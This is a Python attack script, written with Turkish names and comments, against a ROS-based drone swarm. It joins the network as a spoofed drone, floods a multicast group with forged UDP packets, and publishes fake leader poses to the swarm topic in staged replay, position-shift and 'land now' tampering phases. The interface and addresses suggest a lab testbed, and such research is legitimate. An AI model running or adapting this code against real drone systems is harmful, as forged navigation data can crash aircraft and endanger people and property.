#!/usr/bin/env python3
import rospy
from geometry_msgs.msg import PoseStamped
from scapy.all import *
import time, threading, os, sys

INTERFACE      = "tap-d1"
LIDER_IP       = "10.1.1.1"
SAHTE_IP       = "10.1.1.99"
MULTICAST_GRUP = "224.0.0.7"
TOPIC_POSE     = "/swarm/leader_pose"

class HibritAPT:
    def __init__(self):
        self.asama      = "KESIF"
        self.gercek_x   = 0.0
        self.gercek_z   = 0.0
        self.kayitli_x  = 0.0
        self.kayitli_z  = 2.0
        self.t0         = time.time()
        self.ros_aktif  = False
        self.pub        = None

    def log(self, mesaj):
        print(f"[{time.time()-self.t0:6.1f}s] [HYBRID-APT] {mesaj}")

    def pose_cb(self, msg):
        self.gercek_x = msg.pose.position.x
        self.gercek_z = msg.pose.position.z

        if self.asama == "KESIF" and 1.5 < self.gercek_z < 2.5:
            self.kayitli_x = self.gercek_x
            self.kayitli_z = self.gercek_z
            self.asama = "BEKLEME"
            self.log(f"KEŞİF TAMAM: 2m verisi kaydedildi (Z={self.gercek_z:.2f}m)")

    def ag_katmani_flood(self):
        while not rospy.is_shutdown():
            if self.ros_aktif:
                payload = f"SAHTE_DRONE:{SAHTE_IP}:{self.asama}".encode() + b"\x00" * 10
                sendp(
                    Ether() /
                    IP(src=SAHTE_IP, dst=MULTICAST_GRUP, ttl=64) /
                    UDP(sport=9999, dport=10317) /
                    Raw(load=payload[:44]),
                    iface=INTERFACE, verbose=False
                )
            time.sleep(0.1)

    def ros_yayin_dongusu(self):
        rate = rospy.Rate(50)
        while not rospy.is_shutdown():
            if self.ros_aktif and self.pub:
                sahte = PoseStamped()
                sahte.header.stamp    = rospy.Time.now()
                sahte.header.frame_id = "map"

                if self.asama == "REPLAY":
                    sahte.pose.position.x = self.kayitli_x
                    sahte.pose.position.z = self.kayitli_z

                elif self.asama == "MITM":
                    sahte.pose.position.x = self.gercek_x + 10.0
                    sahte.pose.position.z = self.gercek_z

                elif self.asama == "TAMPER":
                    sahte.pose.position.x = self.gercek_x
                    sahte.pose.position.z = 0.0

                if self.asama in ["REPLAY", "MITM", "TAMPER"]:
                    for _ in range(10):
                        self.pub.publish(sahte)
            rate.sleep()

    def calistir(self):
        os.environ['ROS_MASTER_URI'] = 'http://10.1.1.1:11311'
        os.environ['ROS_IP']         = '10.1.1.1'

        rospy.init_node("hybrid_apt", anonymous=True)
        self.pub = rospy.Publisher(TOPIC_POSE, PoseStamped, queue_size=100)
        rospy.Subscriber(TOPIC_POSE, PoseStamped, self.pose_cb)
        time.sleep(1)

        threading.Thread(target=self.ag_katmani_flood,  daemon=True).start()
        threading.Thread(target=self.ros_yayin_dongusu, daemon=True).start()

        self.log("SİSTEM: Lider bekleniyor (2m verisi pusuya yattı)...")

        # 1. KEŞİF: 2m verisi gelene kadar bekle
        while self.asama == "KESIF":
            self.log(f"Lider Z={self.gercek_z:.2f}m | 2m bekleniyor...")
            time.sleep(2)

        self.log(f"Kayıt tamamlandı. Liderin 4.5m'ye çıkması bekleniyor...")

        # DÜZELTME: 1sn'de bir kontrol (eski kod 15sn'de bir kontrol ediyordu)
        # 15sn döngü → geç tetikleme riskini ortadan kaldırıyoruz
        while self.gercek_z < 4.5:
            self.log(f"Lider Z={self.gercek_z:.2f}m | Saldırı tetik: 4.5m")
            time.sleep(1)

        # 3. SIZINTI
        self.log(f"SIZINTI: Sahte drone {SAHTE_IP} ağa katılıyor!")
        self.ros_aktif = True
        time.sleep(3)

        # 4. REPLAY
        self.log(">>> AŞAMA: REPLAY — Sahte drone '2m'deyim' diyor!")
        self.asama = "REPLAY"
        time.sleep(15)

        # 5. MITM
        self.log(">>> AŞAMA: MITM — Sahte drone 'ileri gelin!' diyor!")
        self.asama = "MITM"
        time.sleep(15)

        # 6. DATA TAMPER
        self.log(">>> AŞAMA: DATA TAMPER — Sahte drone 'yere inin!' diyor!")
        self.asama = "TAMPER"
        time.sleep(15)

        self.ros_aktif = False
        self.log("Saldırı tamamlandı! PCAP ve logları kontrol edebilirsin.")

if __name__ == "__main__":
    if os.geteuid() != 0:
        print("[HATA] Root yetkisi gerekli!")
        sys.exit(1)
    HibritAPT().calistir()
